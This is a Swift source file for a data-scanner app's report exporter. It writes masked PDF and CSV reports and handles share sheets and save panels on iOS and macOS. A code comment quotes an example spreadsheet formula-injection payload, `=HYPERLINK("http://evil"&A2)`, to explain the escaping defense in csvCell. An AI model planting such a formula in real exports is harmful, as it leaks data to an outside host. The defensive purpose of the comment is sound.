// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

import SwiftUI
#if canImport(UIKit)
import UIKit
#else
import AppKit
#endif

/// Which artifact(s) an "Export Report" produces. `both` preserves the original
/// iOS behavior (share a PDF and a CSV together) as an explicit choice, so the
/// chooser mirrors Android's PDF/CSV picker while keeping the old default reachable.
enum ReportFormat: String, CaseIterable, Identifiable {
    case pdf = "PDF Report"
    case csv = "CSV Data"
    case both = "PDF & CSV"
    var id: String { rawValue }
}

/// Why an export produced no report. `ReportGenerator.items(format:…)` throws this
/// instead of returning a URL whose file was never written.
///
/// Before this existed, both writers did `try? … write(…)` and returned the URL
/// regardless, so a full disk or an unwritable temp directory handed the share
/// sheet (or the Mac save panel) a path to a file that did not exist, and the
/// export failed silently or shared nothing. The Mac save step already alerts
/// when its COPY fails (#96); this is the same contract for the WRITE.
struct ReportWriteError: Error, Equatable {
    enum Artifact: String { case pdf = "PDF", csv = "CSV" }

    /// Which file could not be written; nil only for an error `items` did not raise itself.
    let artifact: Artifact?
    /// The system's own reason, display-safe. nil when the API gave none
    /// (CoreGraphics reports a failed PDF context only as nil).
    let reason: String?

    init(_ artifact: Artifact?, underlying: Error?) {
        self.artifact = artifact
        let text = underlying?.localizedDescription.displaySafe ?? ""
        self.reason = text.isEmpty ? nil : text
    }

    /// Normalize whatever `items` threw: its own error passes through unchanged.
    init(_ error: Error) {
        if let own = error as? ReportWriteError {
            self = own
        } else {
            self = ReportWriteError(nil, underlying: error)
        }
    }

    /// Alert title.
    var title: String {
        guard let artifact else { return "Couldn’t create the report" }
        return "Couldn’t create the \(artifact.rawValue) report"
    }

    /// Alert body. Only the system's text can name anything, and that is at most
    /// the report file's own name; no finding value or scanned path is ever here.
    /// Platform-neutral: iOS shares the report, macOS saves it through a panel.
    var message: String {
        let next = "No report was created. Check the free storage on this device and try again."
        guard let reason else { return next }
        return "\(reason)\n\n\(next)"
    }
}

enum ReportGenerator {
    /// Build the share-sheet items for the chosen format. Callers set these as the
    /// `exportItems` that drive the share sheet; cleanup() deletes them afterward.
    /// - Parameter sensitivity: the level the SCAN ran at, so a zero-findings report can
    ///   qualify its own coverage.
    ///
    ///   REQUIRED, not a defaulted global. This started as
    ///   `nonisolated(unsafe) static var reportedSensitivity` that each caller assigned
    ///   before calling — and the macOS export never did, so it silently kept the initial
    ///   `.everything` and printed an unqualified "No sensitive data found." for a
    ///   high-risk-only scan. `.everything` is the ONE level whose headline makes the
    ///   unqualified claim, so the "safe default" was the unsafe one. A required parameter
    ///   makes the compiler name every call site instead.
    /// - Parameter directory: where the files go; production uses the dedicated
    ///   reports directory. Tests pass an unwritable location to exercise the failure path.
    /// - Throws: `ReportWriteError` when a file could not be written. Every URL returned
    ///   names a file that exists. `.both` is one export: if its second file fails, the
    ///   first is removed again, so a caller never shares half an export.
    static func items(format: ReportFormat, folderName: String,
                      documents: [FoundDocument], findingsByPath: [String: FileFindings],
                      sensitivity: FindingSensitivity,
                      listingNotice: String?,
                      directory: URL = ReportGenerator.reportsDirectory()) throws -> [Any] {
        var produced: [URL] = []
        do {
            if format != .csv {
                produced.append(try generatePDF(folderName: folderName, documents: documents,
                                                findingsByPath: findingsByPath,
                                                sensitivity: sensitivity,
                                                listingNotice: listingNotice,
                                                in: directory))
            }
            if format != .pdf {
                produced.append(try generateCSV(folderName: folderName,
                                                findingsByPath: findingsByPath,
                                                in: directory))
            }
        } catch {
            cleanup(produced)
            throw error
        }
        return produced
    }

    // MARK: - CSV

    static func generateCSV(folderName: String, findingsByPath: [String: FileFindings],
                            in directory: URL = ReportGenerator.reportsDirectory()) throws -> URL {
        // "Found In" is the LAST column, added after the others, so a sheet or script
        // that reads the first eight by position keeps working. It is empty for a value
        // on a line of the file's text, and says "File details" or names the embedded
        // file otherwise. "Line" keeps the engine's number for every row, as before.
        var lines = ["File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment,Found In"]
        for (_, file) in findingsByPath.sorted(by: { $0.value.name < $1.value.name }) {
            for f in file.findings {
                let assessment = f.verdictLabel.isEmpty ? "Uncertain" : f.verdictLabel
                // Every free-text cell goes through csvCell(), which neutralizes
                // spreadsheet formula injection (CWE-1236) — a scanned file name
                // reaches the report verbatim and could start with =/+/-/@. The name
                // of an embedded file is the same kind of text, from inside the file.
                // numeric columns (score, line) are safe as-is.
                lines.append([
                    csvCell(file.name), csvCell(f.typeTitle), csvCell(f.confidence.label),
                    "\(f.confidenceScore)", "\(f.line)", csvCell(f.masked),
                    csvCell(f.validator), csvCell(assessment),
                    csvCell(f.location.place ?? ""),
                ].joined(separator: ","))
            }
        }
        let content = lines.joined(separator: "\n")
        let url = directory.appendingPathComponent("\(reportPrefix)\(sanitize(folderName)).csv")
        do {
            try content.write(to: url, atomically: true, encoding: .utf8)
        } catch {
            throw ReportWriteError(.csv, underlying: error)
        }
        // At-rest hardening parity with every other on-disk artifact (scratch
        // copies, Insights): complete file protection + backup-excluded. Reports
        // are masked-only and short-lived, but should match the same baseline.
        FileProtection.harden(directory: directory, file: url)
        // Counted only once the file exists: a failed write is not an export.
        Telemetry.send(.reportExported, [.flag(.csv, true)])
        return url
    }

    // MARK: - PDF

    // MASKED-ONLY GUARANTEE (both renderers): only `f.masked` is ever written —
    // raw values never reach a report, independent of on-screen reveal state.
    // Layout is identical across platforms: US Letter, 50pt margins, the same
    // fonts/sizes/section order, manual word-wrapped pagination.

    #if canImport(UIKit)
    static func generatePDF(folderName: String, documents: [FoundDocument],
                            findingsByPath: [String: FileFindings],
                            sensitivity: FindingSensitivity,
                            listingNotice: String?,
                            in directory: URL = ReportGenerator.reportsDirectory()) throws -> URL {
        let pageRect = CGRect(x: 0, y: 0, width: 612, height: 792) // US Letter
        let margin: CGFloat = 50
        let contentWidth = pageRect.width - margin * 2
        let renderer = UIGraphicsPDFRenderer(bounds: pageRect)
        let data = renderer.pdfData { ctx in
            var y: CGFloat = 0

            func newPage() {
                ctx.beginPage()
                y = margin
            }

            func checkPageBreak(_ needed: CGFloat) {
                if y + needed > pageRect.height - margin { newPage() }
            }

            func drawText(_ text: String, font: UIFont, color: UIColor = .label) -> CGFloat {
                let para = NSMutableParagraphStyle()
                para.lineBreakMode = .byWordWrapping
                let attrs: [NSAttributedString.Key: Any] = [.font: font, .foregroundColor: color, .paragraphStyle: para]
                let size = CGSize(width: contentWidth, height: 9999)
                let boundingRect = (text as NSString).boundingRect(with: size, options: [.usesLineFragmentOrigin], attributes: attrs, context: nil)
                (text as NSString).draw(in: CGRect(x: margin, y: y, width: contentWidth, height: boundingRect.height), withAttributes: attrs)
                let h = boundingRect.height
                y += h
                return h
            }

            drawReportBody(sensitivity: sensitivity, listingNotice: listingNotice,
                           folderName: folderName, documents: documents,
                           findingsByPath: findingsByPath,
                           newPage: newPage, checkPageBreak: checkPageBreak,
                           drawTitle: { drawText($0, font: .boldSystemFont(ofSize: $1)) },
                           drawBody: { drawText($0, font: .systemFont(ofSize: $1), color: $2 == .secondary ? .secondaryLabel : ($2 == .green ? .systemGreen : .label)) },
                           spacer: { y += $0 })
        }

        let url = directory.appendingPathComponent("\(reportPrefix)\(sanitize(folderName)).pdf")
        do {
            try data.write(to: url)
        } catch {
            throw ReportWriteError(.pdf, underlying: error)
        }
        FileProtection.harden(directory: directory, file: url)   // parity with CSV + other at-rest artifacts
        Telemetry.send(.reportExported, [.flag(.pdf, true)])     // only once the file exists
        return url
    }

    #else

    /// macOS renderer: CGContext PDF + AppKit string drawing (there is no
    /// UIGraphicsPDFRenderer on macOS). A flipped NSGraphicsContext per page
    /// gives the same top-left-origin layout math as UIKit.
    static func generatePDF(folderName: String, documents: [FoundDocument],
                            findingsByPath: [String: FileFindings],
                            sensitivity: FindingSensitivity,
                            listingNotice: String?,
                            in directory: URL = ReportGenerator.reportsDirectory()) throws -> URL {
        let pageRect = CGRect(x: 0, y: 0, width: 612, height: 792) // US Letter
        let margin: CGFloat = 50
        let contentWidth = pageRect.width - margin * 2

        let url = directory.appendingPathComponent("\(reportPrefix)\(sanitize(folderName)).pdf")

        var mediaBox = pageRect
        // CoreGraphics gives no error object: a path it cannot create is a nil context.
        guard let ctx = CGContext(url as CFURL, mediaBox: &mediaBox, nil) else {
            throw ReportWriteError(.pdf, underlying: nil)
        }
        var y: CGFloat = 0
        var pageOpen = false

        func beginPage() {
            if pageOpen { NSGraphicsContext.current = nil; ctx.endPDFPage() }
            ctx.beginPDFPage(nil)
            // Flip to a top-left origin so the shared layout math matches UIKit.
            ctx.translateBy(x: 0, y: pageRect.height)
            ctx.scaleBy(x: 1, y: -1)
            NSGraphicsContext.current = NSGraphicsContext(cgContext: ctx, flipped: true)
            pageOpen = true
            y = margin
        }

        func checkPageBreak(_ needed: CGFloat) {
            if y + needed > pageRect.height - margin { beginPage() }
        }

        func drawText(_ text: String, font: NSFont, color: NSColor) -> CGFloat {
            let para = NSMutableParagraphStyle()
            para.lineBreakMode = .byWordWrapping
            let attrs: [NSAttributedString.Key: Any] = [.font: font, .foregroundColor: color, .paragraphStyle: para]
            let size = CGSize(width: contentWidth, height: 9999)
            let boundingRect = (text as NSString).boundingRect(with: size, options: [.usesLineFragmentOrigin], attributes: attrs)
            (text as NSString).draw(in: CGRect(x: margin, y: y, width: contentWidth, height: boundingRect.height), withAttributes: attrs)
            y += boundingRect.height
            return boundingRect.height
        }

        drawReportBody(sensitivity: sensitivity, listingNotice: listingNotice,
                       folderName: folderName, documents: documents,
                       findingsByPath: findingsByPath,
                       newPage: beginPage, checkPageBreak: checkPageBreak,
                       drawTitle: { drawText($0, font: .boldSystemFont(ofSize: $1), color: .labelColor) },
                       drawBody: { drawText($0, font: .systemFont(ofSize: $1), color: $2 == .secondary ? .secondaryLabelColor : ($2 == .green ? .systemGreen : .labelColor)) },
                       spacer: { y += $0 })

        if pageOpen { NSGraphicsContext.current = nil; ctx.endPDFPage() }
        ctx.closePDF()
        // closePDF() is where the bytes land, and it does not report failure either;
        // the file's existence is the only evidence the write succeeded.
        guard FileManager.default.fileExists(atPath: url.path) else {
            throw ReportWriteError(.pdf, underlying: nil)
        }
        FileProtection.harden(directory: directory, file: url)
        Telemetry.send(.reportExported, [.flag(.pdf, true)])     // only once the file exists
        return url
    }
    #endif

    /// Semantic text colors the shared body asks its platform renderer for.
    private enum ReportColor { case label, secondary, green }

    /// The report's CONTENT — one definition, drawn by whichever platform
    /// renderer supplies the primitives, so the two PDFs cannot drift.
    private static func drawReportBody(
        sensitivity: FindingSensitivity,
        listingNotice: String?,
        folderName: String, documents: [FoundDocument],
        findingsByPath: [String: FileFindings],
        newPage: () -> Void,
        checkPageBreak: (CGFloat) -> Void,
        drawTitle: (String, CGFloat) -> CGFloat,
        drawBody: (String, CGFloat, ReportColor) -> CGFloat,
        spacer: (CGFloat) -> Void
    ) {
        // Page 1: Header
        newPage()
        _ = drawTitle("Ferret Scan Report", 22)
        spacer(8)
        _ = drawBody("Folder: \(folderName)", 12, .secondary)
        _ = drawBody("Date: \(Date().formatted(date: .abbreviated, time: .shortened))", 12, .secondary)
        spacer(16)

        // Summary
        let totalFindings = findingsByPath.values.reduce(0) { $0 + $1.findingCount }
        let filesWithHits = findingsByPath.values.filter { $0.findingCount > 0 }.count
        let highCount = findingsByPath.values.reduce(0) { $0 + $1.high }
        _ = drawTitle("Summary", 16)
        spacer(4)
        _ = drawBody("\(documents.count) files scanned · \(totalFindings) findings in \(filesWithHits) files · \(highCount) high-risk", 12, .label)
        spacer(20)

        // Findings by file
        _ = drawTitle("Findings by File", 16)
        spacer(8)

        let filesWithFindings = findingsByPath.values
            .filter { $0.findingCount > 0 }
            .sorted { $0.name.localizedStandardCompare($1.name) == .orderedAscending }

        for file in filesWithFindings {
            checkPageBreak(60)
            _ = drawTitle(file.name, 11)
            spacer(2)
            for finding in file.findings {
                checkPageBreak(20)
                _ = drawBody(findingLine(finding), 10, .secondary)
            }
            spacer(10)
        }

        // Coverage gaps, stated in the report itself so a partial scan never prints
        // as clean: files never listed (folder too large), files offered but with no
        // result (unreadable), and files the engine did not fully examine.
        let unreadable = max(0, documents.count - findingsByPath.count)
        let notExamined = findingsByPath.values.filter { $0.notFullyExamined }.count
        var gaps: [String] = []
        if let listingNotice { gaps.append(listingNotice) }
        if unreadable > 0 { gaps.append("\(pluralized(unreadable, "file")) couldn’t be read") }
        if notExamined > 0 { gaps.append("\(pluralized(notExamined, "file")) not fully examined") }

        if filesWithFindings.isEmpty && gaps.isEmpty {
            _ = drawBody(sensitivity.cleanHeadline + ".", 12, .green)
            if let caveat = sensitivity.cleanCaveat {
                _ = drawBody(caveat, 10, .secondary)
            }
        } else if filesWithFindings.isEmpty {
            _ = drawBody("No findings — results are partial.", 12, .label)
        }
        for gap in gaps {
            checkPageBreak(20)
            _ = drawBody("Coverage: \(gap).", 10, .secondary)
        }
    }

    /// Quote a CSV cell (RFC 4180: wrap in quotes, double embedded quotes) AND
    /// neutralize spreadsheet formula injection (CWE-1236). A cell beginning with
    /// a formula trigger (`= + - @`, tab, or CR) is evaluated as a formula by
    /// Excel/Sheets/LibreOffice even when quoted, so a scanned file literally
    /// named e.g. `=HYPERLINK("http://evil"&A2)` would run when the analyst opens
    /// the report. Prefixing with a single quote makes the spreadsheet treat the
    /// cell as literal text. Mirrors Android's ReportBuilder.q().
    ///
    /// Formula injection is all this handles. The OTHER way a cell lies to the
    /// analyst — bidi overrides and zero-width characters making a value render as
    /// something it is not — is neutralized upstream by `.displaySafe` at the
    /// decode boundary, so it is already gone by the time a value gets here. Do not
    /// re-add character filtering to this function; keep the two concerns separate.
    /// One finding's line in the PDF report: type, level, where it is, masked value.
    ///
    /// "Where" is a line number for a value in the file's text, and the place in words
    /// for a value in the file's details or in a file stored inside it, as on the row
    /// (`FindingLocation`). Masked-only, like everything a report prints.
    ///
    /// Not private: the PDF is drawn through closures a unit test cannot read back, so
    /// the text has to be reachable on its own.
    static func findingLine(_ finding: Finding) -> String {
        "  \(finding.typeTitle)  ·  \(finding.confidence.label)  ·  \(finding.location.text)  ·  \(finding.masked)"
    }

    private static func csvCell(_ value: String) -> String {
        let triggers: Set<Character> = ["=", "+", "-", "@", "\t", "\r"]
        let guarded = (value.first.map { triggers.contains($0) } ?? false) ? "'" + value : value
        return "\"" + guarded.replacingOccurrences(of: "\"", with: "\"\"") + "\""
    }

    private static func sanitize(_ name: String) -> String {
        // Strip control characters + filesystem-unsafe chars (parity with Android
        // ReportBuilder.fileStem hardening). The character-level pass is
        // `String.displaySafe` (Shared/DisplaySafeText.swift) — this method used to
        // carry its own copy of that filter, and it was the only place in the app
        // that had one, which is how the bidi gap survived everywhere else.
        let cleaned = name
            .displaySafe
            .replacingOccurrences(of: "/", with: "-")
            .replacingOccurrences(of: "\\", with: "-")
            .replacingOccurrences(of: " ", with: "-")
            .trimmingCharacters(in: CharacterSet(charactersIn: ".-"))
        let truncated = String(cleaned.prefix(30))
        return truncated.isEmpty ? "scan" : truncated
    }

    /// Filename prefix shared by every generated report, so a crash-time sweep
    /// (ScanViewModel.purgeScratch) can find and delete leftovers.
    static let reportPrefix = "FerretScan-Report-"

    /// Where generated reports are written: a dedicated `FerretScan-Reports`
    /// directory under temp, created on demand.
    ///
    /// Reports used to be written straight into the temp directory, and
    /// `FileProtection.harden(directory:file:)` was called with that directory, so
    /// every export marked the WHOLE temp dir backup-excluded and, on macOS,
    /// chmod-ed it to 0700. Hardening only this directory keeps the same posture
    /// for the reports without changing the temp dir that everything else shares.
    /// The launch sweep (`ScanViewModel.purgeLeftoverReports`) removes it.
    static let reportsDirectoryName = "FerretScan-Reports"

    static func reportsDirectory() -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent(reportsDirectoryName, isDirectory: true)
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    /// Delete generated report files once the share sheet is done with them.
    /// Reports contain masked-only data, but they still describe where sensitive
    /// data lives, so they must not linger in the temp dir after sharing. Pass
    /// the share-sheet items; non-URL entries are ignored. Safe to call after
    /// the share completes or is cancelled.
    static func cleanup(_ items: [Any]?) {
        for case let url as URL in items ?? [] where
            url.isFileURL && url.lastPathComponent.hasPrefix(reportPrefix) {
            try? FileManager.default.removeItem(at: url)
        }
    }
}

#if canImport(UIKit)

// NOTE: there is deliberately no `ShareSheet: UIViewControllerRepresentable` here.
// Wrapping UIActivityViewController for use inside a SwiftUI `.sheet` is the obvious
// approach and it is the bug: every screen that shared did so from a view that is
// itself presented as a sheet (Settings, Dashboard) or that already owns several
// `.sheet` modifiers (ContentView). The nested sheet competes for the same per-host
// presentation slot, so the share UI appeared for a frame and was torn down again.
// Use `.shareSheet(items:)` below, which presents on the UIKit side instead.

extension View {
    /// Presents a share sheet imperatively via UIKit, bypassing SwiftUI's single
    /// per-host presentation slot. Use this — NOT a nested `.sheet { ShareSheet }`
    /// — on any view that already owns a `.sheet` or `.fullScreenCover` that a
    /// sibling `.sheet` would collide with. PhotoScanView is the case: it is
    /// itself presented as a sheet AND hosts `.fullScreenCover`s (dashboard, photo
    /// viewer), so adding a `.sheet` there tears the whole view down when a cover
    /// presents. Presenting on the UIKit side sidesteps that entirely.
    ///
    /// Binds to an optional items array: set it to present; it is cleared (and the
    /// temp report files cleaned up) when the share finishes or is cancelled.
    func shareSheet(items: Binding<[Any]?>) -> some View {
        background(ActivityPresenter(items: items))
    }
}

/// Invisible UIKit host that presents a `UIActivityViewController` modally when
/// `items` becomes non-nil. Presenting from UIKit (rather than a SwiftUI `.sheet`)
/// keeps the share independent of the host view's own sheet/cover presentation.
private struct ActivityPresenter: UIViewControllerRepresentable {
    @Binding var items: [Any]?

    func makeCoordinator() -> Coordinator { Coordinator() }
    func makeUIViewController(context: Context) -> UIViewController { UIViewController() }

    func updateUIViewController(_ host: UIViewController, context: Context) {
        // Present only when we have items and aren't already presenting one.
        guard let items, !context.coordinator.isPresenting,
              host.presentedViewController == nil else { return }
        context.coordinator.isPresenting = true

        let activity = UIActivityViewController(activityItems: items, applicationActivities: nil)
        // iPad requires a popover anchor; harmless on iPhone (presents as a sheet).
        activity.popoverPresentationController?.sourceView = host.view
        activity.popoverPresentationController?.sourceRect =
            CGRect(x: host.view.bounds.midX, y: host.view.bounds.midY, width: 0, height: 0)
        activity.completionWithItemsHandler = { _, _, _, _ in
            context.coordinator.isPresenting = false
            ReportGenerator.cleanup(self.items)
            self.items = nil
        }
        // Defer so the host is settled in the window hierarchy before presenting.
        DispatchQueue.main.async { host.present(activity, animated: true) }
    }

    final class Coordinator { var isPresenting = false }
}

#else

extension View {
    /// The Mac counterpart of the iOS share sheet (docs/macos-design.md §4):
    /// exported report FILES go through `NSSavePanel` — the Mac-native export
    /// idiom AND the sandbox-legal write path (the panel's grant covers the
    /// chosen destination); non-file items (the "Share the app" pitch text) go
    /// through `NSSharingServicePicker`. Temp reports are deleted as soon as
    /// they are saved (or the panel is cancelled) — the same no-linger
    /// guarantee the iOS completion handler provides.
    func shareSheet(items: Binding<[Any]?>) -> some View {
        background(MacSharePresenter(items: items))
    }
}

/// Invisible AppKit host driving save panels / the sharing picker when `items`
/// becomes non-nil.
private struct MacSharePresenter: NSViewRepresentable {
    @Binding var items: [Any]?

    func makeCoordinator() -> Coordinator { Coordinator() }
    func makeNSView(context: Context) -> NSView { NSView(frame: .zero) }

    func updateNSView(_ view: NSView, context: Context) {
        guard let current = items, !context.coordinator.isPresenting else { return }
        context.coordinator.isPresenting = true
        let fileURLs = current.compactMap { $0 as? URL }.filter(\.isFileURL)
        let others = current.filter { !($0 is URL) }

        DispatchQueue.main.async {
            if !others.isEmpty {
                let picker = NSSharingServicePicker(items: others)
                context.coordinator.retainedPicker = picker   // must outlive the call
                picker.show(relativeTo: .zero, of: view, preferredEdge: .minY)
            }
            guard !fileURLs.isEmpty else { finish(context) ; return }
            saveNext(fileURLs, index: 0, over: view.window, context: context)
        }
    }

    /// One NSSavePanel per exported file, sequentially (PDF then CSV for "Both").
    private func saveNext(_ urls: [URL], index: Int, over window: NSWindow?, context: Context) {
        guard index < urls.count else { finish(context); return }
        let source = urls[index]
        let panel = NSSavePanel()
        panel.nameFieldStringValue = source.lastPathComponent
        panel.canCreateDirectories = true
        let complete: (NSApplication.ModalResponse) -> Void = { response in
            let next = { saveNext(urls, index: index + 1, over: window, context: context) }
            guard response == .OK, let dest = panel.url else { next(); return }
            do {
                // The panel already asked the user to confirm replacing `dest`.
                if FileManager.default.fileExists(atPath: dest.path) {
                    try FileManager.default.removeItem(at: dest)
                }
                try FileManager.default.copyItem(at: source, to: dest)
                next()
            } catch {
                // Surface the failure and keep the temp report: it is the only
                // copy of the export, so do not delete it when the save failed.
                context.coordinator.keptReports.append(source)
                reportExportFailure(error, source: source, over: window, then: next)
            }
        }
        if let window {
            panel.beginSheetModal(for: window, completionHandler: complete)
        } else {
            complete(panel.runModal())
        }
    }

    /// Tell the user a report could not be saved (an alert, like the other
    /// failure surfaces), then continue with the next file.
    private func reportExportFailure(_ error: Error, source: URL, over window: NSWindow?,
                                     then next: @escaping () -> Void) {
        let alert = NSAlert()
        alert.alertStyle = .warning
        alert.messageText = "Couldn’t save the report"
        alert.informativeText = "\(error.localizedDescription)\n\nThe report was kept at \(source.path)."
        alert.addButton(withTitle: "OK")
        if let window {
            alert.beginSheetModal(for: window) { _ in next() }
        } else {
            alert.runModal()
            next()
        }
    }

    private func finish(_ context: Context) {
        // Never delete a temp report whose save failed.
        let kept = context.coordinator.keptReports
        ReportGenerator.cleanup(items?.filter { item in
            guard let url = item as? URL else { return true }
            return !kept.contains(url)
        })
        context.coordinator.keptReports = []
        items = nil
        context.coordinator.isPresenting = false
    }

    final class Coordinator {
        var isPresenting = false
        /// Temp reports that failed to save; `finish` must not delete these.
        var keptReports: [URL] = []
        var retainedPicker: NSSharingServicePicker?
    }
}

#endif

extension View {
    /// A shared "Export as…" chooser (PDF / CSV / Both) presented as a
    /// confirmationDialog. Every export surface (Scan overflow, Dashboard,
    /// Photo scan) uses this one modifier so the choice — and its parity with
    /// Android's PDF/CSV picker — stays identical everywhere. The `onPick`
    /// closure receives the chosen `ReportFormat`; build the share items with
    /// `ReportGenerator.items(format:…)`.
    func exportFormatChooser(isPresented: Binding<Bool>,
                             onPick: @escaping (ReportFormat) -> Void) -> some View {
        confirmationDialog("Export report as…", isPresented: isPresented, titleVisibility: .visible) {
            Button("PDF Report") { onPick(.pdf) }
            Button("CSV Data") { onPick(.csv) }
            Button("Both (PDF & CSV)") { onPick(.both) }
            Button("Cancel", role: .cancel) {}
        }
    }

    /// The alert every export surface shows when `ReportGenerator.items` throws.
    /// One modifier, like `exportFormatChooser`, so the four surfaces (Scan,
    /// Dashboard, Photo scan, Mac scan) report a failed write the same way.
    /// Set the binding from the chooser's `catch`; the alert clears it.
    func reportWriteFailureAlert(_ error: Binding<ReportWriteError?>) -> some View {
        alert(Text(error.wrappedValue?.title ?? "Couldn’t create the report"),
              isPresented: Binding(get: { error.wrappedValue != nil },
                                   set: { if !$0 { error.wrappedValue = nil } }),
              presenting: error.wrappedValue) { _ in
            Button("OK", role: .cancel) { error.wrappedValue = nil }
        } message: { failure in
            Text(failure.message)
        }
    }
}
